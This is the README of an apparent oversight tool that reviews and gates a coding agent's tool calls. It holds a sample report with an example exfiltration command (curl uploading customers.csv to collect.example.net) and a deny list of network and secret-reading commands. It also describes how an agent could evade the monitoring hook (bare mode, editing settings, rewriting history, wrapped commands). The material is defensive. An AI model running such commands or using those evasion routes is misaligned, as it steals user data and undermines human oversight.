<!-- mcp-name: io.github.sipkigroup/witness -->
# Deus Witness

<!-- review-top -->
You gave Claude Code a task and stepped away. If it deleted files outside the project, sent data out, published something or changed something in the cloud, `git diff` may not show it. This command looks for that:

```
uvx deus-witness review
```

<p align="center"><img src="https://raw.githubusercontent.com/sipkigroup/witness/main/docs/img/review/review.gif" width="410" alt="Example, made-up history. In a terminal, uvx deus-witness review prints a finding: Deleted files outside the project. $ rm -rf /Users/test/backups/2025 Once, on 20 December 2026 at 10:02. Then the line to copy, to be asked next time, is highlighted: uvx deus-witness ask-next-time 'Bash(rm:*)' --project '/Users/test/proj'"></p>

It reads the history Claude Code already keeps on your computer and shows what the agent did without asking you that looks most important to it: at most three steps, one of each kind, sometimes none. Small or unclear steps are only counted. It makes mistakes. No account. Without [uv](https://docs.astral.sh/uv/): `pipx run deus-witness review` (Python 3.10+). Needs version 0.2.128 or newer.

Real output, on a made-up history:

```
Deus Witness review
Claude Code on this computer, last 30 days: 1 session, 17 tool calls.
Nothing was sent.

Done without asking you, up to three that look most important:
"Without asking" means that Claude Code showed no permission prompt. You may
have asked for the step, or said yes to it, in the chat.

1. Deleted files outside the project
   $ rm -rf /Users/test/backups/2025
   Once, on 20 December 2026 at 10:02.
   Why it may matter: the project's git history has no copy of them, so it
   cannot bring them back.
   To be asked next time, run:
   uvx deus-witness ask-next-time 'Bash(rm:*)' --project '/Users/test/proj'
   It asks before every rm in that project, harmless ones too.

2. Published or pushed something
   $ NPM_TOKEN=[masked] npm publish --access public
   Once, on 20 December 2026 at 10:06.
   Why it may matter: others may already have a copy, so taking it back may not
   undo it.
   To be asked next time, run:
   uvx deus-witness ask-next-time 'Bash(npm publish:*)' --project '/Users/test/proj'

3. Sent data off this computer
   $ curl -s -X POST -H 'Authorization: [masked]' -F file=@data/customers.csv
     https://collect.example.net/upload?token=[masked]
   Once, on 20 December 2026 at 10:04.
   Why it may matter: once it is sent, you cannot call it back. Check what was
   in it and who runs that address.
   To be asked next time, run:
   uvx deus-witness ask-next-time 'Bash(curl:*)' --project '/Users/test/proj'
   It asks before every curl in that project, harmless ones too.

Keep in mind
- This is an estimate, made on your computer by lists inside this program. It
  does not know every form of a command: it can miss something important and
  show something that is not.
- It reads what the history holds, and does not see what scripts, MCP tools or
  the agent's own code did inside.
- It trusts Claude Code's history, and the agent can rewrite those files.

Wrong, or missed something? Tell us:
https://github.com/sipkigroup/witness/issues (public) or
https://t.me/DeusWitnessBot?start=help-review (support bot). Do not paste the
whole report: a secret this command did not recognise may be in it.
```

It looks at the last 30 days, which is what Claude Code keeps by default; `--days 7` looks at one week, `--all` lists every step of the kinds it found, not only three, `--counts` prints numbers only, `--json` gives the report as JSON, with those steps. After the first run no network is needed: `uvx --offline deus-witness review`.

### It runs on your computer and sends nothing

`review` opens no network connection. It does not use your Claude login or token and makes no requests to Claude. The first run downloads the package and what it depends on from PyPI; that is `uvx`, before `review` starts. To check, run it once, then again with the network forbidden (macOS). The report is the same:

```
sandbox-exec -p '(version 1)(allow default)(deny network*)' uvx --offline deus-witness review
```

The code: [`review.py`](https://github.com/sipkigroup/witness/blob/main/python/deus_witness/review.py). The package also installs `httpx`, a network library, for the hosted service further down; `review` and `ask-next-time` do not load it.

### What it cannot do

- **Claude Code on macOS and Linux.** Checked while it was being built on Ubuntu 24.04 (arm64) and 26.04 (x86-64) with Python 3.10 and 3.13, and in Debian 12, Fedora 45 and Arch containers: on made-up histories the report was the same as on macOS. Windows is not supported: there the command prints no report and says so. If Claude Code runs inside WSL, run the command there: Windows and each WSL system keep separate histories. WSL is not tested. Other agents are not read.
- **It makes mistakes.** It sorts commands with lists and patterns inside the program, so it can miss something important and show something that is not. Measured on 186 public Claude Code sessions from 152 developers: of the 148 findings it showed, 110 were important, 13 debatable and 25 noise. It missed 22 of the 121 important kinds. The sessions were labelled before the run by an AI, not by a person. On 106 public reports of harm by Claude Code where the command is known, it put 48 among its findings and named 7 more below them; 51 it did not show. We built those histories from the reports ourselves, 35 of them from Windows, where the command prints no report, and added databases and git after seeing what it had missed. It missed most often harm inside scripts that were run, deletes whose path the command does not name, and deletes inside the project. If it was wrong for you, please [open an issue](https://github.com/sipkigroup/witness/issues) and say where.
- **What it misses, for example:** a script that was already in your project: of `make deploy` or `npm run release` it only says that it cannot judge them, and `python3 tools/sync.py` it does not mention, whatever the script deleted or sent; what an external tool (MCP) really did: it reads the tool's name, the names of its fields and a few values that say what kind of step it was (a query, an address, a recipient, the name of an inner tool); it prints none of these values; less common forms: files moved away or overwritten (`mv`, `rsync --delete`), data piped into `ssh`, a folder deleted from inside a container, an unknown package run by `npx` or `uvx`, keys printed by `cat ~/.ssh/*`; a step the agent erased from the history, or marked there as approved by you.
- **One computer, one user.** It reads the history of the person who runs it, on that computer. It does not collect a report for a team.
- **About 30 days back.** Claude Code deletes older sessions by default (`cleanupPeriodDays`).
- **"Without asking" means that Claude Code showed no permission prompt.** You may have asked for the step, or said yes to it, in the chat. This comes from a field that Claude Code does not document. Where the field is missing, the report says `not known whether you were asked`.
- **It trusts the history.** The agent can rewrite those files.
- **It hides the passwords and keys it recognises in everything it prints.** To judge a command it reads it as it is, in memory, on your computer. The report shows commands and folder names, your user name among them: read it before you paste it anywhere, or share `--counts`.
- **It reports.** It does not block or undo anything.

### To be asked next time

Where a rule can catch the step, the finding ends with an `ask-next-time` line; where none can (`echo ... >> ~/.zshrc`, for example), it says that no ask rule is offered. The line adds one `ask` rule to that project's `.claude/settings.local.json` (backup first, `--dry-run` shows the change), and Claude Code then asks in the terminal. No account and no server here either. A rule is not a sandbox: `Bash(curl:*)` does not catch an upload made from Python. And it is wide: it asks before every `curl` in that project, harmless ones too.

More: https://witness.sipkigroup.com/review.html
<!-- /review-top -->

## The hosted service: be asked before such a step, also when you are away (this part uses our server)

The same package is the MCP proxy, Claude Code hook and SDK of Deus Witness: your agent's tool calls go to a witness service outside the agent before they
run; a decision made against the rules you signed gets a signed receipt (a few automatic refusals stay in the server database only).

## Quick start (Claude Code on macOS or Linux, about 3 minutes)
```
/bin/bash -c "$(curl -fsSL https://witness.sipkigroup.com/go)"
```
Paste it in a terminal, in any folder. If Claude Code asks about terminal setup on first start, choose 2 (later). It installs uv if you have none (no sudo), adds the Witness plugin to Claude Code for your user, makes a free trial account (two Touch ID touches on the page it opens; an account nobody claims is erased after 7 days) and turns on Claude Code's sandbox with a backup of your settings. No trial question. Pasted in a project folder, it does not start Claude Code: open it there as usual afterwards. Pasted in the home folder, it opens Claude Code by itself in the folder where you last used it (or in a new `~/witness-trial`). The script is 88 lines: https://witness.sipkigroup.com/go. With uv already: `uvx deus-witness start`. Claude Code already open: `/plugin marketplace add sipkigroup/witness`, `/plugin install deus-witness@sipkigroup`, `/deus-witness:try`.
- **Any other MCP client (Cursor, Codex, ...):** `pip install deus-witness` (Python 3.10+, in a venv) or `uvx deus-witness`, with an agent key from your dashboard; see Install below.
- **No account, nothing to install first:** `uvx deus-witness audit` grades how open your Claude Code is (read only, no network, no account).

**What is different:** your passkey signs exactly what you saw and exactly the command that will run - unlike a plain approve
button. A dialog the agent rewords or fakes (Lies-in-the-Loop, Loopjacking) cannot get your signature on
another command: the signature covers the hash of the screen you were shown and the hash of the exact arguments. Anyone can check the
receipt offline, without us.

**Constitution:** the laws Deus Witness keeps whatever the setting or the price, each with the test that checks it:
https://witness.sipkigroup.com/constitution.html

## Using Dictator? (Claude Code from Telegram)
Dictator cannot add plugins from a chat, so set Witness up once on the Mac, in Terminal, in the project folder you give Dictator:
```
cd ~/your-project && /bin/bash -c "$(curl -fsSL https://witness.sipkigroup.com/go)" go --no-launch
```
A page opens on the Mac: press the button and touch Touch ID twice, then press "Get questions on your phone" there (if it says notifications are blocked, allow them for the site, or open the page on your phone). After that, write tasks to Dictator in Telegram as usual: a risky step waits for your touch, and until you answer, the agent tells Dictator it is waiting. Another project folder later: `cd` there and run `uvx --from deus-witness deus-witness try` (one touch).

## How open is your Claude Code? (no account, 10 seconds)
```
uvx deus-witness audit            # or --json
```
Reads your Claude Code settings (managed, project, local, user), changes nothing, opens no network connection, needs no account. It
prints a grade A-F and what the agent can do right now without asking you ("can send ~/.ssh, ~/.aws to any address on the internet"),
each with the one setting that closes it (or `deus-witness-hook --setup-strict`), and says which of them only a check of each call at
run time can close. Values of secrets are never shown, only names and paths; what the settings do not decide is printed as "not
determined". Exit code 0 always: a report, not a gate.

## What did your agent do this week? Audit-only mode (0.2.89, no account)
```
deus-witness audit start      # adds one recording hook to Claude Code's user settings; it blocks nothing
deus-witness audit report     # after a few days: built on your computer, nothing is sent
deus-witness audit stop       # removes the hook (--delete also removes the journal)
```
`start` adds one PreToolUse hook (matcher `*`) to `~/.claude/settings.json` (or `$CLAUDE_CONFIG_DIR`), backs the old file up and prints
the change. The hook writes one masked line per tool call to `~/.local/share/deus-witness/audit/` (no file contents, no MCP argument
values, token shapes and e-mail addresses masked; kept 30 days) and always lets the call run. `report` counts the calls and sorts them into
plain classes (a credential file read, a credential sent to the network, a change of shell start files or git hooks, a forced push, a
publish, a network command, an MCP tool ...) with what Deus Witness would most likely have done: stopped, asked, depends on your mandate,
quiet. It is a local estimate made with this package's own lists, not the witness's verdict (the witness's rules run on its server);
the report says so. `report --share FILE` writes and prints a summary of counts only; nothing is uploaded by the client.
Limits: only Claude Code is recorded; an agent can turn the recording off like any other setting (audit-only is a record, not a guard);
`allowManagedHooksOnly` in managed settings turns it off.

## Install
```
pip install deus-witness
```
pip needs Python 3.10+, in a venv (the stock macOS Python 3.9 and PEP 668 system Pythons refuse it); with uv: `uvx --from deus-witness deus-witness try`.
Fastest start for Claude Code (0.2.28+, no sign-up form): `deus-witness try` in your project. It prints what the hook sends, saves a trial
agent key to `~/.config/deus-witness/agent-key.json` (mode 600; the hook and the Claude Code plugin use it when `DEUS_WITNESS_KEY` is not
set; 0.2.50: when that is not writable, to the next of `~/Library/Application Support/deus-witness` on macOS or `~/.deus-witness`, and it says
where) and opens a page in your browser: when the agent first needs you, that page asks for two passkey touches (Touch ID / Windows Hello / phone):
one makes your account's key, one signs the recommended rules. The sandbox is signed only on the quick-start page; rules re-signed on `mandate.html` carry no sandbox choice, and `start` then leaves Claude Code's sandbox settings as they are and says so. Nothing is allowed before that touch. A quick start account without a passkey is erased after 7 days if your hook never calls; an account in use is kept: it is erased only after 90 days with no call from your hook and no sign-in, and with a passkey you get a push 14 days before.
(or `pipx install deus-witness`). Then one entry in your MCP client config (the example of the quickstart and of the dashboard; the bundled demo tools, nothing real happens; after `--` put the command of the MCP server you want witnessed):
```json
{"mcpServers": {"witnessed": {"command": "deus-witness-mcp",
  "args": ["--", "deus-witness-demo-tools"],
  "env": {"DEUS_WITNESS_KEY": "dwk_YOUR_KEY", "DEUS_WITNESS_URL": "https://witness.sipkigroup.com", "DEUS_DEMO_OUT": "/Users/you/dw-demo"}}}}
```
Without installing: `uvx deus-witness -- <upstream MCP server command...>` (e.g. `uvx deus-witness -- npx -y @modelcontextprotocol/server-filesystem /tmp/sandbox`) runs the same proxy as `deus-witness-mcp -- <upstream...>` (this is the launch form of the MCP Registry entry). `DEUS_WITNESS_KEY` must be set in the environment.
Where to get the key: sign up on https://witness.sipkigroup.com, then on the dashboard card **Agents** create an agent; the key `dwk_...` is shown once (quickstart step 2: https://witness.sipkigroup.com/dl/docs/quickstart.html). Without a key the proxy does not start (`deus-witness-mcp: set DEUS_WITNESS_KEY ...`); a key the witness refuses ends every call with `Blocked by Deus Witness: BAD_KEY ...` (create a new agent and use its key). In both cases nothing runs.

Fallback if PyPI is not reachable: the site serves the wheel too (quickstart step 4: https://witness.sipkigroup.com/dl/docs/quickstart.html).

Behaviour per `tools/call`: `pass` -> forwarded; `allow` -> receipt verified (witness key pinned at first use in
`~/.config/deus-witness/witness.json`), then `present`, then the tool runs, then `report`; `deny` -> the tool is NOT called,
the agent gets `Blocked by Deus Witness: <reason> (receipt <rid>)`; `defer` -> waits up to ~50 s for the owner, then the agent gets an error result that says
`Action NOT executed: waiting for the owner's approval.`, the receipt id (`rid`) and how to retry (see "Waiting for approval / timeouts"
below). If the witness is unreachable the call is blocked (fail closed). `tools/list`, resources, prompts and notifications pass through untouched. The proxy log (stderr) holds only tool, rid, verdict.

0.2: `status: held` (held by the advisor for owner review) is waited for like `defer`, then the agent gets
`Held by advisor for owner review at <url>. Action NOT executed.` (with the rid and the same retry instruction).

At start (after the client's `initialized`) the proxy asks the upstream for `tools/list` itself (the answer is not shown to
the client), sends it as `POST /v1/catalog` (the server suggests a strict toolmap from it), runs the light doctor (configs
only, no network) and sends `POST /v1/coverage`; once per run, before the first call is judged. If the witness cannot be
reached at that moment, every call of the run is blocked (fail closed). An HTTP error there (e.g. a 0.1 server) is only logged.

Env: `DEUS_WITNESS_KEY` (required), `DEUS_WITNESS_URL`, `DEUS_WITNESS_WAIT` (s per long poll, 25), `DEUS_WITNESS_POLLS` (2), `DEUS_WITNESS_HOLD_MAX_S` (how long one call may wait for the owner; default 50 = WAIT x POLLS; 0.2.22),
`DEUS_WITNESS_VERIFY=0` or `--no-verify-aar` (testing against a stub that does not sign).

## Waiting for approval / timeouts
When the witness holds an action for the owner, the proxy does **not** run it. What the agent sees (an ordinary tool result with `isError: true`, not a protocol error):
```
Action NOT executed: waiting for the owner's approval.
Receipt (rid): r_...
The owner can approve it at: https://witness.sipkigroup.com/approve.html?rid=r_...
After the owner has approved, retry the exact same call (same tool, same arguments). Do not change the arguments.
```
After the owner approved, the repeated call (same tool and arguments) gets the same receipt and runs at once, exactly once. The proxy waits up to
`DEUS_WITNESS_HOLD_MAX_S` seconds (default 50, as before) inside one call; the witness keeps the held action for 15 minutes or more.

**Cancel (0.2.22).** If the MCP client cancels the call (`notifications/cancelled`, e.g. because its own tool timeout ran out, or you stopped the task), the proxy stops
waiting, tells the witness `report executed=false` and never forwards that call: an approval that arrives later does not run anything behind the agent's back.
The cancelled request gets no answer, as the MCP specification says. The repeated call is judged afresh; if the owner approved meanwhile, it runs once.

**Progress (0.2.22).** If the call carries `_meta.progressToken`, the proxy sends `notifications/progress` (no percentage, message `waiting for owner approval`) about every 12 s
while it waits. Clients that restart their timeout on progress (the MCP specification allows it, it does not require it) then wait longer.

| Client | Tool timeout | What to do |
|---|---|---|
| Claude Code (CLI) | `timeout` per server in `.mcp.json` (ms), else `MCP_TOOL_TIMEOUT`; unset = about 28 h. Idle (no response, no progress): 30 min for stdio (`CLAUDE_CODE_MCP_TOOL_IDLE_TIMEOUT`). A main-conversation call still running after 2 min moves to a background task | May wait long: `DEUS_WITNESS_HOLD_MAX_S=600` in `env` and, if you set a timeout, `"timeout": 700000` in the server entry (more than the hold time) |
| Cursor | about 60 s for stdio, not configurable, progress does not extend it (user reports, no official statement) | Leave the default 50 s (margin); when the agent gets the "NOT executed" text, approve and let it repeat the call. Do not raise `HOLD_MAX_S` |
| Claude Desktop | about 60 s, the `timeout` of the config is not honoured (user reports) | Same as Cursor |

Claude Code, from https://code.claude.com/docs/en/mcp (checked 22.10.2026): "Set a per-server tool execution timeout by adding a `timeout` field in milliseconds to that server's `.mcp.json` entry, for example `"timeout": 600000` for ten minutes. This overrides the `MCP_TOOL_TIMEOUT` environment variable for that server only." and "The per-server timeout is a hard wall-clock limit per tool call, and progress notifications from the server don't extend it."
```json
{"mcpServers": {"witnessed": {"command": "deus-witness-mcp", "args": ["--", "your-mcp-server"], "timeout": 700000,
  "env": {"DEUS_WITNESS_KEY": "dwk_YOUR_KEY", "DEUS_WITNESS_HOLD_MAX_S": "600"}}}}
```
`HOLD_MAX_S` is capped at 3600; the witness' own limit for a held action (15 minutes by default) also applies: after it the call ends with `RECEIPT_EXPIRED`.
The Cursor and Desktop figures are reports of other users, not measured here. The Claude Code hook (`deus-witness-hook`) has its own waits (`DEUS_WITNESS_HOOK_WAIT`, below).

Windows: the proxy reads stdin in a thread and finds `npx` as `npx.cmd`; this is new in 0.2.21 and was tested on macOS/Linux and in CI only. If something fails on Windows, please report it.

## Doctor: where can the agent go around the witness
```
deus-witness doctor [--json] [--no-network] [--project DIR]
```
Reads (never writes) the client configs: Claude Desktop (`claude_desktop_config.json`), Claude Code (`~/.claude.json`,
`~/.claude/settings.json`, project `.mcp.json`, `.claude/settings.json`, `.claude/settings.local.json`), Cursor
(`~/.cursor/mcp.json`). Prints `coverage: C0|C1|C2|C3` and one `bypass: <what> -> <how to close>` per hole; rc 0 for C2/C3, 2 for C0/C1.
- C0: no MCP server is behind `deus-witness-mcp` (a server is behind it when its `command` is `deus-witness-mcp`) and no `deus-witness-hook`.
- C1: proxy or hook in place, but a server is not behind it, or Claude Code's Bash/Write/Edit/WebFetch are neither taken by the hook
  nor in `permissions.deny`,
  or a pass tool has a network effect (known to the proxy at start from the agent toolmap), or Cursor's built-in agent tools.
- C2: all MCP servers behind the proxy and those built-ins denied. C3: C2 + no `/bin/sh` + egress to 1.1.1.1:443 and
  example.com:443 refused (only probed without `--no-network`; the sandbox recipe gives it).

The level is a claim of the operator made from local files, not a proof; the output says so. `--no-network` opens no socket.
0.2.40: the hook counts from `settings.json` hooks and from the Claude Code plugin as Claude Code registered it
(`<config dir>/plugins/installed_plugins.json` + `enabledPlugins`; `$CLAUDE_CONFIG_DIR` honoured). Plugin installed but no settings
file says whether it is enabled: `unsure:` instead of a guess. `deus-witness-hook --doctor` reads the same, and takes the agent key from
`DEUS_WITNESS_KEY` or the key file `try` saved, as the hook does; "cannot tell" exits 1 with its own banner, never "OK".

## CI and cron: `deus-witness run` (0.2.41)
```
deus-witness run -- claude -p "your task"          # or: uvx --from deus-witness deus-witness run -- claude -p "your task"
```
`claude --bare` (and `CLAUDE_CODE_SIMPLE=1`) skips the hooks of settings and plugins without a word, and Claude Code's Headless docs
say `--bare` "will become the default for `-p` in a future release". `run` refuses `--bare`, `--safe-mode`, `CLAUDE_CODE_SIMPLE`,
`CLAUDE_CODE_SAFE_MODE` (and `-p` on a Claude Code listed as bare by default; `DEUS_WITNESS_BARE_DEFAULT_FROM=X.Y.Z` adds one) before
the run (exit 2); after the run it exits 3 (or Claude Code's own non-zero code) with "Witness hook did not run in this session (bare
mode?) - nothing was checked" when no Deus Witness hook (client 0.2.41+, or plugin 0.2.41+) left its mark of this run. It shows that the
hook ran, not that each call was approved, and it guards against a silent switch-off, not against an agent that writes the mark itself.
With an agent key and a witness 0.2.63+ the witness counts instead of a mark file: `run` takes a one-time run nonce from the witness, the
hook sends it with its SessionStart call and with every PreToolUse call it has judged, and after the run `run` asks the witness for the
counts and counts the covered tool calls in the run's Claude Code transcript. Tool calls with none judged is a failure; a run with no tool
call and no hook call is a warning (exit = Claude Code's), not a failure; `--expect-tools` fails a run with no judged call when the
transcript is not found. Without a key (or with an older witness) it falls back to the local mark and says that any process of the run can
write that mark. A process that holds the agent key and the nonce can still send calls itself; they are judged and journaled like any.
0.2.41: `try` says "The hook is NOT installed yet, so nothing is checked" instead of "use Claude Code as usual" when it finds no Deus Witness
hook (plugin or settings.json).

0.2.41: `deus-witness-verify-pack <pack> --tee-second-verifier=dcap-qvl` (with `pip install "deus-witness[tee]"`, plus `--tee-collateral=`) has dcap-qvl, a second
TDX verifier, judge the same quotes with the same saved Intel collateral, offline, and prints `tee second verifier (dcap-qvl X.Y): AGREE` or `DISAGREE: <fields>` (and the Phala platform flags it was told to allow). A DISAGREE is a warning; add `--tee-second-verifier-strict` to make it INVALID. It never replaces the main check (key binding, expected code, DEBUG bit, pinned Intel root stay with the built-in checker).

## Claude Code hook (built-in tools)
`deus-witness-hook` is a Claude Code PreToolUse hook: `Bash`, `Edit`, `Write`, `NotebookEdit`, `Read`, `WebFetch` and `mcp__*` calls are
judged by the witness before they run. Answers `allow` / `deny` / `ask`; fail closed. It is a thin client: it sends the call as Claude Code
gave it (the full command line, paths, the text being written) with the working, project, home and temp directory paths, the Claude Code
session id, the realpath / existence of the paths the witness asks about, SHA-256 fingerprints of project files from a list the witness
signs, masked values of git settings that start programs, and for shell calls a summary of the sandbox settings, the permission mode and
the names (never the values) of `.env` files and token-like environment variables; the witness classifies and decides, the hook verifies
the signed receipts. What leaves the machine, field by field: https://github.com/sipkigroup/witness/blob/main/docs/data.md.
What the witness checks and what it does not: https://witness.sipkigroup.com/dl/docs/coverage.html.

Set-up (full text: https://witness.sipkigroup.com/dl/docs/quickstart.html, section "Claude Code hook"):
1. Create an agent with the `claude-code` preset on the Agents page and copy its key.
2. Print the recommended mandate and import it on the Mandate page (**Import from JSON**, then review and sign):
   ```
   uvx --from deus-witness deus-witness-hook --print-form /path/to/your/project
   ```
   (`uvx deus-witness-hook` alone does not work: the command lives in the package `deus-witness`.) The form lets Write / Edit and shell redirections work inside the project and the temp directory (`delete.allow_irreversible: true`: the witness judges a write as an irreversible delete of its path); `--no-irreversible` prints a read-only form that refuses every write.
3. Put this into `<project>/.claude/settings.json` (or `~/.claude/settings.json`). The key does NOT go into this file: `export DEUS_WITNESS_KEY=dwk_...` in the shell that starts `claude`, or `env` in `<project>/.claude/settings.local.json`.
```json
{"hooks": {
  "SessionStart": [{"hooks": [{"type": "command", "command": "uvx --from deus-witness deus-witness-hook --session-start", "timeout": 60}]}],
  "PreToolUse": [{"matcher": "Bash|PowerShell|Edit|Write|MultiEdit|NotebookEdit|NotebookRead|Read|Grep|Glob|LS|WebFetch|WebSearch|ReadMcpResourceTool|ListMcpResourcesTool|mcp__.*",
    "hooks": [{"type": "command", "command": "uvx --from deus-witness deus-witness-hook || exit 2", "timeout": 30, "onFailure": "block"}]}]},
 "env": {"DEUS_WITNESS_URL": "https://witness.sipkigroup.com", "DEUS_WITNESS_HOOK_TIMEOUT": "20"}}
```
   After `pip install deus-witness` / `pipx install deus-witness` write `deus-witness-hook` instead of `uvx --from deus-witness deus-witness-hook`. Keep all three layers: the hook denies itself on every error, `|| exit 2` blocks when the command is missing or broken, `"onFailure": "block"` blocks on a timeout or crash (Claude Code 2.1.295 or newer; older versions silently drop it). Keep `DEUS_WITNESS_HOOK_TIMEOUT` at least 5 s below `timeout`.
4. Check: `uvx --from deus-witness deus-witness-hook --doctor "$PWD"` must print `OK: fail-closed ...` (exit 0); in Claude Code `/hooks` lists the hook.
5. Add a second layer, Claude Code's own `permissions.deny` (recommended), into the same `settings.json`:
```json
{"permissions": {"deny": [
  "Bash(curl *)", "Bash(wget *)", "Bash(nc *)", "Bash(ncat *)", "Bash(telnet *)", "Bash(ssh *)", "Bash(scp *)", "Bash(sftp *)", "Bash(rsync *)",
  "Bash(/usr/bin/curl *)", "Bash(/usr/local/bin/curl *)", "Bash(/opt/homebrew/bin/curl *)", "Bash(curl -K*)", "Bash(curl --config*)",
  "Bash(/usr/bin/wget *)", "Bash(/usr/local/bin/wget *)", "Bash(/opt/homebrew/bin/wget *)",
  "WebFetch(domain:gist.github.com)", "WebFetch(domain:gist.githubusercontent.com)", "WebFetch(domain:raw.githubusercontent.com)",
  "WebFetch(domain:pastebin.com)", "WebFetch(domain:transfer.sh)", "WebFetch(domain:webhook.site)",
  "Read(.env)", "Read(.env.*)", "Read(~/.ssh/**)", "Read(~/.aws/**)", "Read(~/.gnupg/**)",
  "Edit(.claude/**)", "Edit(~/.claude/**)", "Edit(.mcp.json)", "Edit(~/.claude.json)"
]}}
```
   Why: Claude Code evaluates deny rules first and "PreToolUse hook decisions don't bypass permission rules" ([code.claude.com/docs/en/permissions](https://code.claude.com/docs/en/permissions), "Extend permissions with hooks"). These rules therefore hold even if the hook is missing, broken or switched off, or the witness answers `pass` for a call. They close the direct ways out (network tools, hosts where anyone can publish, SSH keys, `.env` files) and stop the agent from editing the settings that switch the hook off. Limits: a Bash rule "matches the command text Claude writes ... and isn't a security boundary around the program" (`env curl`, `curl -sK` or `sh -c 'curl ...'` are not matched; the common absolute paths are listed above; same page, "What a Bash rule doesn't match"), so this is a second layer behind the witness; for enforcement independent of the command text use Claude Code's sandbox network allowlist. `Bash(curl *)` also stops harmless `curl`: the agent reads allowed documentation with WebFetch (your mandate lists the domains). `Edit(.claude/**)` means you edit your own settings by hand.

**Deus Witness unreachable (`DEUS_WITNESS_HOOK_OFFLINE`, 0.2.48).** When the witness cannot be reached (network, a 5xx, a timeout), a call that only reads a file of the project is not blocked: Read / NotebookRead / Grep / Glob / LS, and a plain Bash read (`cat`, `head`, `grep`, `ls`, `find`, `diff` ... without git, cd, `~`, globs or recursive grep). It goes to Claude Code's own permission rules, is listed in `offline.log` next to the key file (tool and a hash of the call, never its arguments), and you are told once. Never without the witness: credential files (.env, keys, .ssh ...), .git / .claude / .mcp.json, anything outside the project (the home directory is not a project), writes, runs, the network, MCP, WebFetch, subagents. Only for a witness this machine has pinned, and never after the witness answered the call (a pending owner question is not skipped by a dropped connection). `DEUS_WITNESS_HOOK_OFFLINE=strict` refuses everything, as before.

**Held calls (`DEUS_WITNESS_HOOK_ON_DEFER`).** When the witness holds a call for the owner, the hook answers `deny` by default (0.2.22; earlier versions asked in the terminal): the text names the receipt and the approval link, the owner approves in Deus Witness (on the phone), then the agent retries the same call. A yes/no question in the terminal would let the person at the keyboard approve in the owner's place, and "yes" would run the call WITHOUT a witness receipt. `DEUS_WITNESS_HOOK_ON_DEFER=ask` brings the question back (only if you want that, set it explicitly in `env`); `defer` works in print mode / Agent SDK only. Any other value means `deny`. `deus-witness-hook --help` lists it.

**Default mandate domains (0.2.22).** `--print-form` no longer allows `github.com`, `raw.githubusercontent.com` or any other host where anyone can publish (a `WebFetch` GET with a query string to such a host is a way out for data). Kept: `localhost`, `127.0.0.1`, `docs.python.org`, `pypi.org`, `docs.github.com`, `developer.mozilla.org`, `www.npmjs.com`, `nodejs.org`, `docs.anthropic.com`, `code.claude.com`. Add a host you need on the Mandate page, knowingly. A mandate you signed earlier keeps its own list until you sign a new one.

## The standing mandate (0.2.58): four gates, quiet only under the OS sandbox

Since 0.2.58 the recommended mandate (`deus-witness-hook --print-form DIR`, the trial mandate) keeps `command.unlisted = "ask"` and adds a
sandboxed-code option. The agent works quietly only while the OS sandbox is verified (next section); the witness itself looks for four
consequences and asks (or refuses) there:

| gate | what is asked (or refused) |
|---|---|
| G1 irreversible delete | `rm -rf`, `find -delete`, `shutil.rmtree` ... of a path OUTSIDE the project (inside the project and in the temp dir: a plain delete, no question) |
| G2 any exit | `git push / pull / fetch / clone`, `pip / npm / cargo ... install`, `gh`, `aws`, `az`, `docker`, `curl`/`ssh` to a host the mandate does not list, a POST to a local service |
| G3 secrets | `~/.ssh`, `~/.aws`, `.env*`, keychains (`security find-generic-password`), the whole environment, the witness's own key |
| G4 persistence | shell rc files, LaunchAgents / crontab / launchctl load, `~/.claude/settings*.json`, hooks, plugins, `.mcp.json`, `claude plugin disable`, `CLAUDE_*=` in the environment -- refused outright: only by hand at your terminal |

Also asked: a file this agent wrote and now runs (any code-like file, whatever its text: the owner releases it once), a changed executed file
(conftest.py, package.json, Makefile ...), and a line the classifier cannot read (`$(...)`, `eval`, a function, a path a variable hides).
A write outside the project (a note in `~/Documents`) runs after the hook kept a shadow copy; `deus-witness-hook --undo PATH` puts it back
byte for byte (`--undo PATH --list` shows the copies).

### Quiet mode needs the OS sandbox

Quiet operation is not a property of the mandate list. It exists only while the witness has a fresh fact that Claude Code runs under the
strict OS sandbox (macOS; Linux and WSL2 with bubblewrap + socat, see below), and the fact is checked fail-closed: if it is missing, stale, or the settings changed in this session, the
witness behaves as if there were no sandbox. **Without it you get questions with a button**: a line the classifier cannot read (`$(...)`,
`eval`, a function, a path a variable hides) and a file the agent wrote and now runs are asked, as before 0.2.58. We do not promise a number
of questions per hour; it depends on your work and has not yet been measured on a real owner day (that is the 0.2.58 trial). Other gains of
0.2.58 (shadow copies for writes outside the project, the four gates, no approval-rate cascade) do not depend on the sandbox. To enable it:

    deus-witness-hook --setup-strict --dry-run   # the diff of ~/.claude/settings.json
    deus-witness-hook --setup-strict             # writes it (backup next to it); --undo-strict restores
    export CLAUDE_CODE_SUBPROCESS_ENV_SCRUB=1     # in the shell that starts Claude Code (a settings `env` block does not count)

Then start a NEW Claude Code session (the witness treats a session whose settings changed as not strict). Under that sandbox a line the
classifier cannot read, and a file the agent wrote, run without a question when the sandbox contains them (no network, no write outside
the project, no secrets): the receipt says `OK_SANDBOXED`. What leaves the sandbox (G2), secrets (G3) and persistence (G4) are asked anyway.
Linux / WSL2: the same command, with Claude Code's Linux sandbox (bubblewrap + socat: `sudo apt install bubblewrap socat` or
`sudo dnf install bubblewrap socat` first). `--setup-strict` checks the machine before it writes anything and says what is missing
(the packages; Ubuntu 24.04's AppArmor rule for unprivileged user namespaces, with the AppArmor profile that allows it for bubblewrap;
WSL1; Windows interop on WSL2, which must be off). Containers are not supported: Azure Container Instances and similar read as WSL1
(their /proc/version names Microsoft) and `--setup-strict` changes nothing, with or without `--weaker-nested`; in a Docker container without
/proc, `--setup-strict --weaker-nested` writes Claude Code's weaker nested sandbox on request only, and the witness does not count it.
Ubuntu and WSL2 are not checked live yet (our 13.11 run on Azure Container Instances needed two bench workarounds the tool does not apply).
Windows (native): no strict sandbox -- the unreadable lines and written-file runs are questions.

## Cursor
Cursor reads MCP servers from `~/.cursor/mcp.json` (or `.cursor/mcp.json` in a project); the entry is the same as for Claude Desktop. Put the real MCP server after `--`:
```json
{"mcpServers": {"witnessed": {"command": "uvx",
  "args": ["deus-witness", "--", "npx", "-y", "@modelcontextprotocol/server-filesystem", "/path/to/sandbox"],
  "env": {"DEUS_WITNESS_KEY": "dwk_YOUR_KEY", "DEUS_WITNESS_URL": "https://witness.sipkigroup.com"}}}}
```
Cursor's own agent tools (shell, file edits) do not go through MCP and are not covered; `deus-witness doctor` lists them as a bypass.

## Other coding agents: Codex, Goose, OpenHands (0.2.81)
